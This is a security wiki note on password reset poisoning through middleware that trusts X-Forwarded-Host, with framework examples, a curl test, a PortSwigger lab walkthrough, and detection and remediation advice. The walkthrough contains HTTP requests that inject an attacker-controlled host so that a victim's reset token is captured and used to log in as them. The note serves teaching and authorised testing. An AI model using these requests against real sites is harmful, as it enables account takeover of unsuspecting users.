# Password reset poisoning via middleware

The application is careful with the `Host` header. The middleware in front of it is not — it rewrites `Host` from `X-Forwarded-Host` before the application ever sees the request, so the framework's own trust in `Host` becomes the vulnerability.

> [!warning] Authorised use only
> The attack's final step depends on a real person clicking a link that sends their password-reset token to a server you control. That is unsolicited contact under a false pretext, and it needs explicit written scope covering both the header injection and the email delivery. The vulnerability itself is fully demonstrable against your own account — do that instead wherever the engagement allows.

---

## Overview

This is [[Password-Reset-Poisoning]] with one extra layer, and the layer is what makes it interesting. The application code looks correct:

```php
// Looks fine — Host is normally set by the server, not the client.
$link = 'https://' . $request->getHost() . '/forgot-password?temp-forgot-password-token=' . $token;
```

`getHost()` is trustworthy *if* nothing upstream rewrites it. But rewriting it is exactly what middleware is for: a framework running behind a reverse proxy must reconstruct the client's original hostname, and the conventional way is to read `X-Forwarded-Host`. Many frameworks do this by default.

```text
attacker → X-Forwarded-Host: evil.example.net
             ↓
        middleware rewrites Host from the forwarded header
             ↓
        application reads Host, trusts it, builds the link
```

Neither component is wrong on its own. The middleware honours a forwarding header as designed; the application trusts `Host` as designed. The vulnerability lives in the assumption connecting them — that anything setting `X-Forwarded-Host` is a proxy you own — and nothing verifies it.

This is the same shape as [[URL-based-access-control-can-be-circumvented]]: two components with different views of one request, and the attacker supplying the header that decides.

Classification: [CWE-640](https://cwe.mitre.org/data/definitions/640.html), with the trust failure at [CWE-807](https://cwe.mitre.org/data/definitions/807.html) *Reliance on Untrusted Inputs in a Security Decision*. `WSTG-ATHN-09`.

---

## How It Works

### Frameworks that rewrite by default

The behaviour is documented and intentional, which is why it is so widespread:

| Stack | Mechanism |
| --- | --- |
| Symfony / Laravel | Trusted-proxy configuration; honours `X-Forwarded-Host` when the hop is trusted — and in some configurations when it is not |
| Express (`trust proxy`) | `req.hostname` derives from `X-Forwarded-Host` once enabled |
| Django (`USE_X_FORWARDED_HOST`) | `request.get_host()` prefers the forwarded header |
| ASP.NET Core | Forwarded Headers Middleware, with `KnownProxies` frequently left unset |
| Nginx / Apache as a proxy | Commonly configured to pass the header through unchanged |

The recurring configuration error is enabling the rewrite without restricting *which* hops may set it. Enabling it is the visible step; restricting it is the step that gets skipped.

### The header set to test

```text
X-Forwarded-Host
X-Host
X-Forwarded-Server
X-HTTP-Host-Override
Forwarded: host=evil.example.net
```

Duplicate `Host` headers are worth trying alongside these, since the proxy and the application may resolve the duplication differently.

---

## Finding It

**1. Establish the baseline.** Request a reset for your own account and record the exact hostname in the emailed link.

**2. Inject one header at a time, targeting your own address**, and read the resulting email:

```bash
curl -sS -o /dev/null \
  -H 'X-Forwarded-Host: your-collaborator-host.example.net' \
  -d "username=$ME" \
  https://target.example.com/forgot-password
```

If the link's hostname changed, the finding is confirmed — with no third party involved. This is the whole proof.

**3. Use an out-of-band collaborator host as the injected value.** Any interaction it records tells you the link was not only built but fetched, which distinguishes "the email contains a bad hostname" from "something actually followed it".

**4. Sweep the remaining headers.** Applications typically honour exactly one, and which one identifies the middleware in use.

**5. Check whether the rewrite affects anything else.** The same trusted-proxy misconfiguration usually influences absolute URLs in emails generally, OAuth `redirect_uri` construction, CORS origin reflection and rate-limit keying — all worth testing once you know the header is honoured.

**6. Test whether the application validates the result.** Some frameworks rewrite `Host` and then check it against an allowed-hosts list. A rewrite that is subsequently validated is not exploitable, and saying so accurately matters.

---

## Exploitation

### Lab walkthrough — PortSwigger `password-reset-poisoning-via-middleware`

**Credentials:** `wiener:peter`; **Target:** `carlos` — **Goal:** log in as Carlos.

1. Request a password reset for your own account, `wiener`, and read the email in the exploit server's email client. Note the link and its hostname.
2. Send the reset request to Repeater and add a forwarding header pointing at your exploit server:

   ```http
   POST /forgot-password HTTP/2
   Host: target-lab.web-security-academy.net
   X-Forwarded-Host: exploit-REDACTED.exploit-server.net
   Content-Type: application/x-www-form-urlencoded

   username=wiener
   ```

3. Read the new email. The link now points at your exploit server, confirming the middleware honours the header. **This is the finding, established against your own account.**
4. Repeat the request with `username=carlos`:

   ```http
   POST /forgot-password HTTP/2
   Host: target-lab.web-security-academy.net
   X-Forwarded-Host: exploit-REDACTED.exploit-server.net
   Content-Type: application/x-www-form-urlencoded

   username=carlos
   ```

5. The lab's simulated victim clicks the link. Open the exploit server's **access log** and find the request carrying the token:

   ```text
   GET /forgot-password?temp-forgot-password-token=REDACTED
   ```

6. Visit the **real** lab host with that token, set a new password, and log in as `carlos` to solve the lab.

Lab: <https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware>

> [!note]
> Step 3 and step 5 answer different questions. Step 3 proves the application builds links from a header you control — that is the vulnerability. Step 5 proves a victim will hand you the token — that is the impact. On a real engagement you will usually be authorised for the first and not the second.

---

## Impact

Identical to [[Password-Reset-Poisoning]] — account takeover via a genuine email carrying a genuine token to an attacker-controlled host — with two aggravating factors specific to the middleware route:

- **The application code passes review.** A developer reading the reset handler sees `getHost()` and correctly concludes it is server-side. The defect is in configuration, in a different repository, maintained by a different team.
- **The blast radius exceeds the reset flow.** A trusted-proxy misconfiguration affects every absolute URL the application generates: verification emails, invitations, OAuth redirects, webhook callbacks and anything keyed on hostname. One misconfiguration, many findings.

---

## Detection

The signals are those of [[Password-Reset-Poisoning]], with one addition that pinpoints this variant specifically.

- **Outbound link hostname against an allow-list — still the decisive rule.** Log the hostname used to build every emailed link and compare it to your configured domains at send time. This catches the attack before the victim receives anything, and it is agnostic to which header caused it.
- **Forwarding headers arriving from untrusted hops — the variant-specific signal.** Log `X-Forwarded-Host`, `X-Host`, `Forwarded` and relatives **as received**, alongside the real socket address. Behind a genuine proxy these are written by your infrastructure, so a client-supplied value on an untrusted hop is unambiguous and close to zero false positive.
- **Disagreement between the proxy's `Host` and the application's.** Log the hostname as each tier sees it, joined by a shared request identifier. Divergence is the vulnerability expressed directly as telemetry, and it is the most complete detection available — it also catches the [[URL-based-access-control-can-be-circumvented|access-control]] instance of the same trust failure.
- **Reset requests naming accounts unrelated to the requesting source**, especially many in one window.
- **Token redeemed from a different network context than the one that requested it.**

> [!warning]
> **Where the logging usually fails.** Most deployments log the *rewritten* hostname at the application and the *original* header at the proxy, and never join them. Each tier then reports a perfectly ordinary request. Capture both with a shared request ID, or this class stays invisible in exactly the environments where it is exploitable.

---

## Remediation

### 1. Restrict which hops may set forwarding headers

The direct fix. Configure your framework's trusted-proxy setting with the actual addresses of your proxies, and strip client-supplied forwarding headers at the outermost edge:

```nginx
# Discard anything the client sent; set only what we vouch for.
proxy_set_header X-Forwarded-Host $host;
proxy_set_header X-Host "";
proxy_set_header Forwarded "";
```

### 2. Build links from configuration, not from the request

Belt and braces, and the fix that survives a future proxy change. A hardcoded base URL from configuration means no header — rewritten or not — can influence the link. For multi-tenant systems, resolve the hostname from the **account's** tenant record.

### 3. Validate the resulting host against an allow-list

Even after a legitimate rewrite, check the final hostname against the set you serve and reject anything else. Frameworks that offer an allowed-hosts setting should have it populated, not left at a wildcard default.

### 4. Audit everything else the rewrite touches

OAuth `redirect_uri` construction, CORS origin reflection, verification and invitation emails, rate-limit keying, and absolute URLs in API responses. The misconfiguration is one setting with many consequences.

### 5. Set `Referrer-Policy: no-referrer` on the reset page

And serve no third-party assets there.

### 6. Alert on the outbound hostname and the untrusted-hop header

Both counters from Detection. After remediation both should be permanently zero.

---

## References

- [PortSwigger Web Security Academy — Password reset poisoning via middleware](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware)
- [PortSwigger Research — Practical HTTP Host header attacks](https://portswigger.net/research/practical-http-host-header-attacks)
- [OWASP WSTG — 4.4.9 Testing for Weak Password Change or Reset Functionalities (WSTG-ATHN-09)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/09-Testing_for_Weak_Password_Change_or_Reset_Functionalities)
- [OWASP Cheat Sheet — Forgot Password](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html)
- [RFC 7239 — Forwarded HTTP Extension](https://www.rfc-editor.org/rfc/rfc7239.html)
- [RFC 9110 §7.2 — Host and authority](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-authority)
- [CWE-640 — Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html)
- [CWE-807 — Reliance on Untrusted Inputs in a Security Decision](https://cwe.mitre.org/data/definitions/807.html)

---

## Related

- [[Password-Reset-Poisoning]] — the base attack and the full header set.
- [[Password-Reset]] — the workflow and its five failure families.
- [[Password-Reset-Broken-Logic]] — token binding, the other way this flow gives up an account.
- [[URL-based-access-control-can-be-circumvented]] — the same middleware trust failure, against authorisation.
- [[Username-Enumeration-via-Response-Timing]] — forged client-address headers defeating a rate limiter.
- [[Testing-for-Bypassing-Authentication-Schema]] — the broader bypass methodology.
- [[Authentication-Testing]] — the module model.
